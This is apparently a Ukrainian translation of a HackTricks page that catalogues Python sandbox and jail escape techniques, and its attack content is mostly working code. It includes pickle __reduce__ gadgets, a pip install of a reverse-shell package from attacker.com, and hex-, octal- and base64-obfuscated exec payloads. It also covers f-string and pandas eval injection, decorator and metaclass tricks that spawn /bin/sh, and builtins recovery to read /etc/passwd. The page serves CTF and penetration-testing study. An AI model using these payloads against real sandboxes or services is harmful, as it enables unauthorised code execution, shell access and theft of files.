# <span class="translation-source-anchor" id="bypass-python-sandboxes"></span>Обхід пісочниць Python

{{#include ../../../banners/hacktricks-training.md}}

Ось кілька прийомів обходу захисту пісочниці Python і виконання довільних команд.<sup>[[1]](#references)[[2]](#references)</sup>

{{#ref}}
js2py-sandbox-escape-cve-2024-28397.md
{{#endref}}


## <span class="translation-source-anchor" id="command-execution-libraries"></span>Бібліотеки для виконання команд

Насамперед потрібно з’ясувати, чи можна безпосередньо виконувати код за допомогою вже імпортованої бібліотеки, або ж імпортувати будь-яку з таких бібліотек:

```python
os.system("ls")
os.popen("ls").read()
commands.getstatusoutput("ls")
commands.getoutput("ls")
commands.getstatus("file/path")
subprocess.call("ls", shell=True)
subprocess.Popen("ls", shell=True)
pty.spawn("ls")
pty.spawn("/bin/bash")
platform.os.system("ls")
pdb.os.system("ls")

#Import functions to execute commands
importlib.import_module("os").system("ls")
importlib.__import__("os").system("ls")
imp.load_source("os","/usr/lib/python3.8/os.py").system("ls")
imp.os.system("ls")
imp.sys.modules["os"].system("ls")
sys.modules["os"].system("ls")
__import__("os").system("ls")
import os
from os import *

#Other interesting functions
open("/etc/passwd").read()
open('/var/www/html/input', 'w').write('123')

#In Python2.7
execfile('/usr/lib/python2.7/os.py')
system('ls')
```

Пам’ятайте, що функції _**open**_ і _**read**_ можуть стати в пригоді, щоб **читати файли** у пісочниці Python і **написати код** який можна **виконати** , щоб **обійти** пісочницю.

> [!CAUTION] > Функція **Python2 input()** дає змогу виконати код Python до аварійного завершення програми.

Python спершу намагається **завантажити бібліотеки з поточного каталогу** (наведена команда виведе шляхи, звідки Python завантажує модулі): `python3 -c 'import sys; print(sys.path)'`

![Обхід пісочниць Python — бібліотеки для виконання команд: Python спершу намагається завантажити бібліотеки з поточного каталогу (наведена команда виведе шляхи, звідки Python завантажує модулі...](<../../../images/image (559).png>)

## <span class="translation-source-anchor" id="bypass-pickle-sandbox-with-the-default-installed-python-packages"></span>Обхід пісочниці pickle за допомогою стандартних пакетів Python

### <span class="translation-source-anchor" id="default-packages"></span>Стандартні пакети

**Список попередньо встановлених** пакетів можна знайти тут: [https://docs.qubole.com/en/latest/user-guide/package-management/pkgmgmt-preinstalled-packages.html](https://docs.qubole.com/en/latest/user-guide/package-management/pkgmgmt-preinstalled-packages.html)\
Зверніть увагу: за допомогою pickle можна змусити середовище Python **імпортувати довільні бібліотеки** , встановлені в системі.\
Наприклад, під час завантаження наведений нижче pickle імпортує бібліотеку pip, щоб скористатися нею:

```python
#Note that here we are importing the pip library so the pickle is created correctly
#however, the victim doesn't even need to have the library installed to execute it
#the library is going to be loaded automatically

import pickle, os, base64, pip
class P(object):
    def __reduce__(self):
        return (pip.main,(["list"],))

print(base64.b64encode(pickle.dumps(P(), protocol=0)))
```

Докладніше про роботу pickle читайте тут: [https://checkoway.net/musings/pickle/](https://checkoway.net/musings/pickle/).<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="pip-package"></span>Пакет pip

Прийом від **@isHaacK**

Якщо у вас є доступ до `pip` або `pip.main()`, можна встановити довільний пакет і отримати зворотну оболонку, виконавши:

```bash
pip install http://attacker.com/Rerverse.tar.gz
pip.main(["install", "http://attacker.com/Rerverse.tar.gz"])
```

Завантажити пакет для створення зворотної оболонки можна тут. Зверніть увагу: перш ніж використовувати його, потрібно **розпакувати його, змінити `setup.py` і вказати свою IP-адресу для зворотної оболонки**:

{{#file}}
Reverse.tar (1).gz
{{#endfile}}

> [!TIP]
> Цей пакет називається `Reverse`. Однак його спеціально створено так, що після завершення роботи зі зворотною оболонкою решта встановлення завершується помилкою, тож після виходу **на сервері не залишиться жодного додатково встановленого пакета Python** .

## <span class="translation-source-anchor" id="python-expression-evaluation-probe"></span>Перевірка обчислення виразів Python

Якщо здається, що введені дані обчислюються як вираз Python, нешкідливий виклик `str()` може допомогти підтвердити, що результат справді виконується, а не відображається без змін. Узгодьте лапки навколо нього з контекстом ін’єкції:<sup>[[19]](#references)</sup>

```python
"+str(True)+"  # If True is printed, the expression was evaluated.
```

Не вважайте цю перевірку саму по собі доказом того, що можна виконувати довільні інструкції або команди операційної системи: точка обробки може підтримувати лише обмежену мову виразів.

Пов’язані точки входу у вебзастосунках: [ін’єкція шаблонів на боці сервера](../../../pentesting-web/ssti-server-side-template-injection/README.md) та [десеріалізація](../../../pentesting-web/deserialization/README.md).

## <span class="translation-source-anchor" id="eval-ing-python-code"></span>Виконання коду Python через eval

> [!WARNING]
> Зауважте, що exec підтримує багаторядкові рядки та ";", а eval — ні (перевірте оператор walrus)

Якщо певні символи заборонені, можна використати **шістнадцяткове/вісімкове/B64** представлення, щоб **обійти** обмеження:

```python
exec("print('RCE'); __import__('os').system('ls')") #Using ";"
exec("print('RCE')\n__import__('os').system('ls')") #Using "\n"
eval("__import__('os').system('ls')") #Eval doesn't allow ";"
eval(compile('print("hello world"); print("heyy")', '<stdin>', 'exec')) #This way eval accept ";"
__import__('timeit').timeit("__import__('os').system('ls')",number=1)
#One liners that allow new lines and tabs
eval(compile('def myFunc():\n\ta="hello word"\n\tprint(a)\nmyFunc()', '<stdin>', 'exec'))
exec(compile('def myFunc():\n\ta="hello word"\n\tprint(a)\nmyFunc()', '<stdin>', 'exec'))
```

```python
#Octal
exec("\137\137\151\155\160\157\162\164\137\137\50\47\157\163\47\51\56\163\171\163\164\145\155\50\47\154\163\47\51")
#Hex
exec("\x5f\x5f\x69\x6d\x70\x6f\x72\x74\x5f\x5f\x28\x27\x6f\x73\x27\x29\x2e\x73\x79\x73\x74\x65\x6d\x28\x27\x6c\x73\x27\x29")
#Base64
exec('X19pbXBvcnRfXygnb3MnKS5zeXN0ZW0oJ2xzJyk='.decode("base64")) #Only python2
exec(__import__('base64').b64decode('X19pbXBvcnRfXygnb3MnKS5zeXN0ZW0oJ2xzJyk='))
```

### <span class="translation-source-anchor" id="f-string-re-evaluation-sinks"></span>Вразливі місця повторного обчислення f-рядків

Інша, але дуже поширена помилка — **вставити дані, контрольовані зловмисником, у рядок, а потім обчислити цей рядок як f-рядок**. Це **не** Jinja/SSTI: сам інтерпретатор Python виконує все, що міститься всередині `{...}`, на другому етапі обчислення:<sup>[[10]](#references)</sup>

```python
def template(first, last, gender):
    text = f"Patient {first} {last} ({gender})"
    return eval(f"f'''{text}'''")
```

```python
s = "2+3"
eval(f"f'''{s}'''")
# '2+3'

s = "{2+3}"
eval(f"f'''{s}'''")
# '5'
```

Отже, якщо фігурні дужки, лапки, крапки, підкреслення та круглі дужки дозволені, такий payload зазвичай забезпечує виконання команд:

```python
{__import__("os").popen("id").read()}
```

Якщо пробіли або метасимволи оболонки фільтруються, обгорніть команду в Base64 і декодуйте її всередині виразу:

```python
{__import__("os").popen(__import__("base64").b64decode("aWQK").decode()).read()}
```

Корисні шаблони для пошуку:

- `eval(f"f'''{user_input}'''")`
- `eval(f'f"{user_input}"')`
- Код, який формує шаблон із даних користувача, а потім викликає `eval`, `exec` або `compile` для відновленого рядка
- Обробники XML/JSON, які перевіряють символи за допомогою регулярних виразів, але все одно дозволяють `{}` і лапки

Якщо вразливе місце розташоване за кінцевою точкою Flask, яка розбирає необроблений XML/байти з `request.data`, пам’ятайте, що `curl -d` за замовчуванням використовує `application/x-www-form-urlencoded`, через що `request.data` може бути порожнім. Натомість використовуйте тип вмісту **не для форми** :

```bash
curl http://127.0.0.1:54321/addPatient \
  -X POST \
  -H 'Content-Type: application/xml' \
  -d '<patient><firstname>a</firstname><lastname>b</lastname><sender_app>app</sender_app><timestamp>1</timestamp><birth_date>01/01/2000</birth_date><gender>{2+3}</gender></patient>'
```

### <span class="translation-source-anchor" id="other-libraries-that-allow-to-eval-python-code"></span>Інші бібліотеки, що дозволяють виконувати код Python через eval

```python
#Pandas
import pandas as pd
df = pd.read_csv("currency-rates.csv")
df.query('@__builtins__.__import__("os").system("ls")')
df.query("@pd.io.common.os.popen('ls').read()")
df.query("@pd.read_pickle('http://0.0.0.0:6334/output.exploit')")

# The previous options work but others you might try give the error:
# Only named functions are supported
# Like:
df.query("@pd.annotations.__class__.__init__.__globals__['__builtins__']['eval']('print(1)')")
```

Також дивіться приклад обходу ізольованого обчислювача в генераторах PDF у реальних умовах:

- Обчислення виразів у потрійних дужках ReportLab/xhtml2pdf [[[...]]] → RCE (CVE-2023-33733). Це використовує rl_safe_eval, щоб отримати доступ до function.__globals__ і os.system через обчислювані атрибути (наприклад, колір шрифту), і повертає допустиме значення, щоб рендеринг продовжувався без збоїв.<sup>[[7]](#references)[[8]](#references)[[9]](#references)</sup>

{{#ref}}
reportlab-xhtml2pdf-triple-brackets-expression-evaluation-rce-cve-2023-33733.md
{{#endref}}

## <span class="translation-source-anchor" id="operators-and-short-tricks"></span>Оператори та короткі трюки

```python
# walrus operator allows generating variable inside a list
## everything will be executed in order
## From https://ur4ndom.dev/posts/2020-06-29-0ctf-quals-pyaucalc/
[a:=21,a*2]
[y:=().__class__.__base__.__subclasses__()[84]().load_module('builtins'),y.__import__('signal').alarm(0), y.exec("import\x20os,sys\nclass\x20X:\n\tdef\x20__del__(self):os.system('/bin/sh')\n\nsys.modules['pwnd']=X()\nsys.exit()", {"__builtins__":y.__dict__})]
## This is very useful for code injected inside "eval" as it doesn't support multiple lines or ";"
```

## <span class="translation-source-anchor" id="structural-pattern-matching-as-an-implicit-attribute-read"></span>Структурне зіставлення з шаблоном як неявне читання атрибутів

У Python 3.10+ шаблон класу спочатку перевіряє `isinstance(subject, Class)`. Для позиційного шаблону Python зіставляє позиції через `Class.__match_args__` і внутрішньо читає ці атрибути об’єкта subject.<sup>[[18]](#references)</sup>

Фільтр AST, який відхиляє лише читання `ast.Attribute` або виклики `getattr()`, може не помітити цей шлях через `ast.MatchClass`. Для цього потрібно, щоб `match/case` були дозволені, а клас зіставлення мав змінюваний `__match_args__`; це не спосіб обходу, якщо перевірюваний об’єкт обгорнуто проксі, що забезпечує ті самі обмеження.<sup>[[17]](#references)</sup>

Наприклад, `namedtuple()` може створити змінюваний клас, навіть якщо серед доступних вбудованих функцій немає `__build_class__`. Якщо буквальні рядки dunder фільтруються, сформуйте ім’я під час виконання. Наведений нижче шаблон отримує `__reduce_ex__`, не читаючи його через синтаксис атрибутів у поданому коді; у повідомленому випадку з пісочницею протокол 4 повернув справжню функцію Python `copyreg.__newobj__` першим елементом у рецепті відновлення.<sup>[[17]](#references)</sup>

```python
from collections import namedtuple

def dunder(name):
    return chr(95)*2 + name + chr(95)*2

Record = namedtuple("Record", "value")
Record.__match_args__ = (dunder("reduce_ex"),)
match Record(1):
    case Record(reduce_method):
        function = reduce_method(4)[0]
print(function)  # <function __newobj__ ...>
```

Другий шаблон класу має зіставитися з цією справжньою функцією, перш ніж зможе прочитати `__globals__`. Заміна `_safe_type()`, про яку повідомлялося, повертала **змінний проксі типу функції** для `type(lambda: None)`, який, попри це, проходив перевірку на екземпляр функції. Лише завдяки такій поведінці небезпечного проксі наведене далі продовження може розкрити оригінальний словник `__builtins__` і його запис `__import__`; справжній незмінний тип функції таким способом змінити не можна. Див. [відновлення builtins](#builtins), щоб дізнатися про подальші примітиви для імпорту та виконання команд.<sup>[[17]](#references)</sup>

```python
FunctionProxy = type(lambda: None)  # vulnerable sandbox's replacement type()
FunctionProxy.__match_args__ = (dunder("globals"),)
match function:
    case FunctionProxy(module_globals):
        real_builtins = module_globals[dunder("builtins")]
        importer = real_builtins[dunder("import")]
```

## <span class="translation-source-anchor" id="bypassing-protections-through-encodings-utf-7"></span>Обхід захисту за допомогою кодувань (UTF-7)

У [**цьому описі**](https://blog.arkark.dev/2022/11/18/seccon-en/#misc-latexipy) UFT-7 використовується для завантаження й виконання довільного коду Python у середовищі, яке нібито є пісочницею:<sup>[[11]](#references)</sup>

```python
assert b"+AAo-".decode("utf_7") == "\n"

payload = """
# -*- coding: utf_7 -*-
def f(x):
    return x
    #+AAo-print(open("/flag.txt").read())
""".lstrip()
```

Обійти захист також можна за допомогою інших кодувань, наприклад `raw_unicode_escape` і `unicode_escape`.

## <span class="translation-source-anchor" id="python-execution-without-calls"></span>Виконання Python без викликів

Якщо ви перебуваєте в тюрмі Python, яка **не дозволяє здійснювати виклики**, усе одно є способи **виконувати довільні функції й код** та **команди**.

### <span class="translation-source-anchor" id="rce-with-decorators"></span>RCE за допомогою [декораторів](https://docs.python.org/3/glossary.html#term-decorator)

```python
# From https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/
@exec
@input
class X:
    pass

# The previous code is equivalent to:
class X:
    pass
X = input(X)
X = exec(X)

# So just send your python code when prompted and it will be executed


# Another approach without calling input:
@eval
@'__import__("os").system("sh")'.format
class _:pass
```

### <span class="translation-source-anchor" id="rce-creating-objects-and-overloading"></span>RCE через створення об’єктів і перевантаження

Якщо ви можете **оголосити клас** і **створити об’єкт** цього класу, то можете **написати або перевизначити різні методи** , які можна **викликати** **без** **потреби викликати їх безпосередньо**.

#### <span class="translation-source-anchor" id="rce-with-custom-classes"></span>RCE за допомогою власних класів

Можна змінити деякі **методи класу** (_перевизначивши наявні методи класу або створивши новий клас_), щоб вони **виконували довільний код** , коли їх **викликають** , не викликаючи їх безпосередньо.

```python
# This class has 3 different ways to trigger RCE without directly calling any function
class RCE:
    def __init__(self):
        self += "print('Hello from __init__ + __iadd__')"
    __iadd__ = exec #Triggered when object is created
    def __del__(self):
        self -= "print('Hello from __del__ + __isub__')"
    __isub__ = exec #Triggered when object is created
    __getitem__ = exec #Trigerred with obj[<argument>]
    __add__ = exec #Triggered with obj + <argument>

# These lines abuse directly the previous class to get RCE
rce = RCE() #Later we will see how to create objects without calling the constructor
rce["print('Hello from __getitem__')"]
rce + "print('Hello from __add__')"
del rce

# These lines will get RCE when the program is over (exit)
sys.modules["pwnd"] = RCE()
exit()

# Other functions to overwrite
__sub__ (k - 'import os; os.system("sh")')
__mul__ (k * 'import os; os.system("sh")')
__floordiv__ (k // 'import os; os.system("sh")')
__truediv__ (k / 'import os; os.system("sh")')
__mod__ (k % 'import os; os.system("sh")')
__pow__ (k**'import os; os.system("sh")')
__lt__ (k < 'import os; os.system("sh")')
__le__ (k <= 'import os; os.system("sh")')
__eq__ (k == 'import os; os.system("sh")')
__ne__ (k != 'import os; os.system("sh")')
__ge__ (k >= 'import os; os.system("sh")')
__gt__ (k > 'import os; os.system("sh")')
__iadd__ (k += 'import os; os.system("sh")')
__isub__ (k -= 'import os; os.system("sh")')
__imul__ (k *= 'import os; os.system("sh")')
__ifloordiv__ (k //= 'import os; os.system("sh")')
__idiv__ (k /= 'import os; os.system("sh")')
__itruediv__ (k /= 'import os; os.system("sh")') (Note that this only works when from __future__ import division is in effect.)
__imod__ (k %= 'import os; os.system("sh")')
__ipow__ (k **= 'import os; os.system("sh")')
__ilshift__ (k<<= 'import os; os.system("sh")')
__irshift__ (k >>= 'import os; os.system("sh")')
__iand__ (k = 'import os; os.system("sh")')
__ior__ (k |= 'import os; os.system("sh")')
__ixor__ (k ^= 'import os; os.system("sh")')
```

#### <span class="translation-source-anchor" id="crating-objects-with-metaclasses"></span>Створення об’єктів за допомогою [метакласів](https://docs.python.org/3/reference/datamodel.html#metaclasses)

Головна можливість метакласів полягає в тому, що вони дають змогу **створити екземпляр класу без безпосереднього виклику конструктора** , створивши новий клас із цільовим класом як метакласом.<sup>[[15]](#references)</sup>

```python
# Code from https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/ and fixed
# This will define the members of the "subclass"
class Metaclass(type):
    __getitem__ = exec # So Sub[string] will execute exec(string)
# Note: Metaclass.__class__ == type

class Sub(metaclass=Metaclass): # That's how we make Sub.__class__ == Metaclass
    pass # Nothing special to do

Sub['import os; os.system("sh")']

## You can also use the tricks from the previous section to get RCE with this object
```

#### <span class="translation-source-anchor" id="creating-objects-with-exceptions"></span>Створення об’єктів за допомогою винятків

Коли **виникає виняток** , об’єкт **Exception** **створюється** без потреби безпосередньо викликати конструктор (трюк від [**@\_nag0mez**](https://mobile.twitter.com/_nag0mez)):

```python
class RCE(Exception):
    def __init__(self):
        self += 'import os; os.system("sh")'
    __iadd__ = exec #Triggered when object is created
raise RCE #Generate RCE object


# RCE with __add__ overloading and try/except + raise generated object
class Klecko(Exception):
  __add__ = exec

try:
  raise Klecko
except Klecko as k:
  k + 'import os; os.system("sh")' #RCE abusing __add__

## You can also use the tricks from the previous section to get RCE with this object
```

### <span class="translation-source-anchor" id="more-rce"></span>Інші способи RCE

```python
# From https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/
# If sys is imported, you can sys.excepthook and trigger it by triggering an error
class X:
    def __init__(self, a, b, c):
        self += "os.system('sh')"
    __iadd__ = exec
sys.excepthook = X
1/0 #Trigger it

# From https://github.com/google/google-ctf/blob/master/2022/sandbox-treebox/healthcheck/solution.py
# The interpreter will try to import an apt-specific module to potentially
# report an error in ubuntu-provided modules.
# Therefore the __import__ functions are overwritten with our RCE
class X():
  def __init__(self, a, b, c, d, e):
    self += "print(open('flag').read())"
  __iadd__ = eval
__builtins__.__import__ = X
{}[1337]
```

### <span class="translation-source-anchor" id="read-file-with-builtins-help--license"></span>Читання файлів за допомогою вбудованих help і license

```python
__builtins__.__dict__["license"]._Printer__filenames=["flag"]
a = __builtins__.help
a.__class__.__enter__ = __builtins__.__dict__["license"]
a.__class__.__exit__ = lambda self, *args: None
with (a as b):
    pass
```

## <span class="translation-source-anchor" id="builtins"></span>Вбудовані об’єкти

- [**Вбудовані функції Python 2**](https://docs.python.org/2/library/functions.html)
- [**Вбудовані функції Python 3**](https://docs.python.org/3/library/functions.html)

Якщо ви маєте доступ до об’єкта **`__builtins__`** , ви можете імпортувати бібліотеки (зауважте, що тут також можна використовувати інше представлення рядка, показане в останньому розділі):

```python
__builtins__.__import__("os").system("ls")
__builtins__.__dict__['__import__']("os").system("ls")
```

### <span class="translation-source-anchor" id="no-builtins"></span>Без вбудованих функцій

Якщо у вас немає `__builtins__`, ви не зможете імпортувати нічого й навіть читати або записувати файли, оскільки **усі глобальні функції** (як-от `open`, `import`, `print`...) **не завантажені**.\
Однак **за замовчуванням Python імпортує багато модулів у пам’ять**. Ці модулі можуть здаватися безпечними, але деякі з них **також імпортують небезпечні** функції, доступ до яких можна використати навіть для **виконання довільного коду**.<sup>[[4]](#references)[[5]](#references)</sup>

У наведених нижче прикладах показано, як **зловживати** деякими з цих «**безпечних**» завантажених модулів, щоб **отримати доступ** до **небезпечних** **функцій** у них.

**Python 2**

```python
#Try to reload __builtins__
reload(__builtins__)
import __builtin__

# Read recovering <type 'file'> in offset 40
().__class__.__bases__[0].__subclasses__()[40]('/etc/passwd').read()
# Write recovering <type 'file'> in offset 40
().__class__.__bases__[0].__subclasses__()[40]('/var/www/html/input', 'w').write('123')

# Execute recovering __import__ (class 59s is <class 'warnings.catch_warnings'>)
().__class__.__bases__[0].__subclasses__()[59]()._module.__builtins__['__import__']('os').system('ls')
# Execute (another method)
().__class__.__bases__[0].__subclasses__()[59].__init__.__getattribute__("func_globals")['linecache'].__dict__['os'].__dict__['system']('ls')
# Execute recovering eval symbol (class 59 is <class 'warnings.catch_warnings'>)
().__class__.__bases__[0].__subclasses__()[59].__init__.func_globals.values()[13]["eval"]("__import__('os').system('ls')")

# Or you could obtain the builtins from a defined function
get_flag.__globals__['__builtins__']['__import__']("os").system("ls")
```

#### <span class="translation-source-anchor" id="python3"></span>Python 3

```python
# Obtain builtins from a globally defined function
# https://docs.python.org/3/library/functions.html
help.__call__.__builtins__ # or __globals__
license.__call__.__builtins__ # or __globals__
credits.__call__.__builtins__ # or __globals__
print.__self__
dir.__self__
globals.__self__
len.__self__
__build_class__.__self__

# Obtain the builtins from a defined function
get_flag.__globals__['__builtins__']

# Get builtins from loaded classes
[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__) and "builtins" in x.__init__.__globals__ ][0]["builtins"]
```

[**Нижче наведено більшу функцію**](#recursive-search-of-builtins-globals) для пошуку десятків/**сотень** **місць** , де можна знайти **вбудовані функції**.

#### <span class="translation-source-anchor" id="python2-and-python3"></span>Python 2 і Python 3

```python
# Recover __builtins__ and make everything easier
__builtins__= [x for x in (1).__class__.__base__.__subclasses__() if x.__name__ == 'catch_warnings'][0]()._module.__builtins__
__builtins__["__import__"]('os').system('ls')
```

### <span class="translation-source-anchor" id="builtins-payloads"></span>Пейлоади для вбудованих функцій

```python
# Possible payloads once you have found the builtins
__builtins__["open"]("/etc/passwd").read()
__builtins__["__import__"]("os").system("ls")
# There are lots of other payloads that can be abused to execute commands
# See them below
```

## <span class="translation-source-anchor" id="globals-and-locals"></span>Глобальні та локальні змінні

Перевірка **`globals`** і **`locals`** — це хороший спосіб з’ясувати, до чого можна отримати доступ.

```python
>>> globals()
{'__name__': '__main__', '__doc__': None, '__package__': None, '__loader__': <class '_frozen_importlib.BuiltinImporter'>, '__spec__': None, '__annotations__': {}, '__builtins__': <module 'builtins' (built-in)>, 'attr': <module 'attr' from '/usr/local/lib/python3.9/site-packages/attr.py'>, 'a': <class 'importlib.abc.Finder'>, 'b': <class 'importlib.abc.MetaPathFinder'>, 'c': <class 'str'>, '__warningregistry__': {'version': 0, ('MetaPathFinder.find_module() is deprecated since Python 3.4 in favor of MetaPathFinder.find_spec() (available since 3.4)', <class 'DeprecationWarning'>, 1): True}, 'z': <class 'str'>}
>>> locals()
{'__name__': '__main__', '__doc__': None, '__package__': None, '__loader__': <class '_frozen_importlib.BuiltinImporter'>, '__spec__': None, '__annotations__': {}, '__builtins__': <module 'builtins' (built-in)>, 'attr': <module 'attr' from '/usr/local/lib/python3.9/site-packages/attr.py'>, 'a': <class 'importlib.abc.Finder'>, 'b': <class 'importlib.abc.MetaPathFinder'>, 'c': <class 'str'>, '__warningregistry__': {'version': 0, ('MetaPathFinder.find_module() is deprecated since Python 3.4 in favor of MetaPathFinder.find_spec() (available since 3.4)', <class 'DeprecationWarning'>, 1): True}, 'z': <class 'str'>}

# Obtain globals from a defined function
get_flag.__globals__

# Obtain globals from an object of a class
class_obj.__init__.__globals__

# Obtaining globals directly from loaded classes
[ x for x in ''.__class__.__base__.__subclasses__() if "__globals__" in dir(x) ]
[<class 'function'>]

# Obtaining globals from __init__ of loaded classes
[ x for x in ''.__class__.__base__.__subclasses__() if "__globals__" in dir(x.__init__) ]
[<class '_frozen_importlib._ModuleLock'>, <class '_frozen_importlib._DummyModuleLock'>, <class '_frozen_importlib._ModuleLockManager'>, <class '_frozen_importlib.ModuleSpec'>, <class '_frozen_importlib_external.FileLoader'>, <class '_frozen_importlib_external._NamespacePath'>, <class '_frozen_importlib_external._NamespaceLoader'>, <class '_frozen_importlib_external.FileFinder'>, <class 'zipimport.zipimporter'>, <class 'zipimport._ZipImportResourceReader'>, <class 'codecs.IncrementalEncoder'>, <class 'codecs.IncrementalDecoder'>, <class 'codecs.StreamReaderWriter'>, <class 'codecs.StreamRecoder'>, <class 'os._wrap_close'>, <class '_sitebuiltins.Quitter'>, <class '_sitebuiltins._Printer'>, <class 'types.DynamicClassAttribute'>, <class 'types._GeneratorWrapper'>, <class 'warnings.WarningMessage'>, <class 'warnings.catch_warnings'>, <class 'reprlib.Repr'>, <class 'functools.partialmethod'>, <class 'functools.singledispatchmethod'>, <class 'functools.cached_property'>, <class 'contextlib._GeneratorContextManagerBase'>, <class 'contextlib._BaseExitStack'>, <class 'sre_parse.State'>, <class 'sre_parse.SubPattern'>, <class 'sre_parse.Tokenizer'>, <class 're.Scanner'>, <class 'rlcompleter.Completer'>, <class 'dis.Bytecode'>, <class 'string.Template'>, <class 'cmd.Cmd'>, <class 'tokenize.Untokenizer'>, <class 'inspect.BlockFinder'>, <class 'inspect.Parameter'>, <class 'inspect.BoundArguments'>, <class 'inspect.Signature'>, <class 'bdb.Bdb'>, <class 'bdb.Breakpoint'>, <class 'traceback.FrameSummary'>, <class 'traceback.TracebackException'>, <class '__future__._Feature'>, <class 'codeop.Compile'>, <class 'codeop.CommandCompiler'>, <class 'code.InteractiveInterpreter'>, <class 'pprint._safe_key'>, <class 'pprint.PrettyPrinter'>, <class '_weakrefset._IterationGuard'>, <class '_weakrefset.WeakSet'>, <class 'threading._RLock'>, <class 'threading.Condition'>, <class 'threading.Semaphore'>, <class 'threading.Event'>, <class 'threading.Barrier'>, <class 'threading.Thread'>, <class 'subprocess.CompletedProcess'>, <class 'subprocess.Popen'>]
# Without the use of the dir() function
[ x for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__)]
[<class '_frozen_importlib._ModuleLock'>, <class '_frozen_importlib._DummyModuleLock'>, <class '_frozen_importlib._ModuleLockManager'>, <class '_frozen_importlib.ModuleSpec'>, <class '_frozen_importlib_external.FileLoader'>, <class '_frozen_importlib_external._NamespacePath'>, <class '_frozen_importlib_external._NamespaceLoader'>, <class '_frozen_importlib_external.FileFinder'>, <class 'zipimport.zipimporter'>, <class 'zipimport._ZipImportResourceReader'>, <class 'codecs.IncrementalEncoder'>, <class 'codecs.IncrementalDecoder'>, <class 'codecs.StreamReaderWriter'>, <class 'codecs.StreamRecoder'>, <class 'os._wrap_close'>, <class '_sitebuiltins.Quitter'>, <class '_sitebuiltins._Printer'>, <class 'types.DynamicClassAttribute'>, <class 'types._GeneratorWrapper'>, <class 'warnings.WarningMessage'>, <class 'warnings.catch_warnings'>, <class 'reprlib.Repr'>, <class 'functools.partialmethod'>, <class 'functools.singledispatchmethod'>, <class 'functools.cached_property'>, <class 'contextlib._GeneratorContextManagerBase'>, <class 'contextlib._BaseExitStack'>, <class 'sre_parse.State'>, <class 'sre_parse.SubPattern'>, <class 'sre_parse.Tokenizer'>, <class 're.Scanner'>, <class 'rlcompleter.Completer'>, <class 'dis.Bytecode'>, <class 'string.Template'>, <class 'cmd.Cmd'>, <class 'tokenize.Untokenizer'>, <class 'inspect.BlockFinder'>, <class 'inspect.Parameter'>, <class 'inspect.BoundArguments'>, <class 'inspect.Signature'>, <class 'bdb.Bdb'>, <class 'bdb.Breakpoint'>, <class 'traceback.FrameSummary'>, <class 'traceback.TracebackException'>, <class '__future__._Feature'>, <class 'codeop.Compile'>, <class 'codeop.CommandCompiler'>, <class 'code.InteractiveInterpreter'>, <class 'pprint._safe_key'>, <class 'pprint.PrettyPrinter'>, <class '_weakrefset._IterationGuard'>, <class '_weakrefset.WeakSet'>, <class 'threading._RLock'>, <class 'threading.Condition'>, <class 'threading.Semaphore'>, <class 'threading.Event'>, <class 'threading.Barrier'>, <class 'threading.Thread'>, <class 'subprocess.CompletedProcess'>, <class 'subprocess.Popen'>]
```

[**Нижче наведено більшу функцію**](#recursive-search-of-builtins-globals) для пошуку десятків/**сотень** **місць** , де можна знайти **глобальні змінні**.

## <span class="translation-source-anchor" id="discover-arbitrary-execution"></span>Пошук способів довільного виконання коду

Тут я хочу пояснити, як легко виявляти **завантажені небезпечніші функції** та пропонувати надійніші експлойти.

#### <span class="translation-source-anchor" id="accessing-subclasses-with-bypasses"></span>Доступ до підкласів за допомогою обходів захисту

Одна з найчутливіших частин цієї техніки — можливість **отримати доступ до базових підкласів**. У попередніх прикладах це робилося за допомогою `''.__class__.__base__.__subclasses__()`, але є й **інші можливі способи**:

```python
#You can access the base from mostly anywhere (in regular conditions)
"".__class__.__base__.__subclasses__()
[].__class__.__base__.__subclasses__()
{}.__class__.__base__.__subclasses__()
().__class__.__base__.__subclasses__()
(1).__class__.__base__.__subclasses__()
bool.__class__.__base__.__subclasses__()
print.__class__.__base__.__subclasses__()
open.__class__.__base__.__subclasses__()
defined_func.__class__.__base__.__subclasses__()

#You can also access it without "__base__" or "__class__"
# You can apply the previous technique also here
"".__class__.__bases__[0].__subclasses__()
"".__class__.__mro__[1].__subclasses__()
"".__getattribute__("__class__").mro()[1].__subclasses__()
"".__getattribute__("__class__").__base__.__subclasses__()

# This can be useful in case it is not possible to make calls (therefore using decorators)
().__class__.__class__.__subclasses__(().__class__.__class__)[0].register.__builtins__["breakpoint"]() # From https://github.com/salvatore-abello/python-ctf-cheatsheet/tree/main/pyjails#no-builtins-no-mro-single-exec

#If attr is present you can access everything as a string
# This is common in Django (and Jinja) environments
(''|attr('__class__')|attr('__mro__')|attr('__getitem__')(1)|attr('__subclasses__')()|attr('__getitem__')(132)|attr('__init__')|attr('__globals__')|attr('__getitem__')('popen'))('cat+flag.txt').read()
(''|attr('\x5f\x5fclass\x5f\x5f')|attr('\x5f\x5fmro\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')(1)|attr('\x5f\x5fsubclasses\x5f\x5f')()|attr('\x5f\x5fgetitem\x5f\x5f')(132)|attr('\x5f\x5finit\x5f\x5f')|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('popen'))('cat+flag.txt').read()
```

### <span class="translation-source-anchor" id="finding-dangerous-libraries-loaded"></span>Пошук завантажених небезпечних бібліотек

Наприклад, знаючи, що бібліотека **`sys`** дає змогу **імпортувати довільні бібліотеки**, можна знайти всі **завантажені модулі, які імпортували sys**:

```python
[ x.__name__ for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__) and "sys" in x.__init__.__globals__ ]
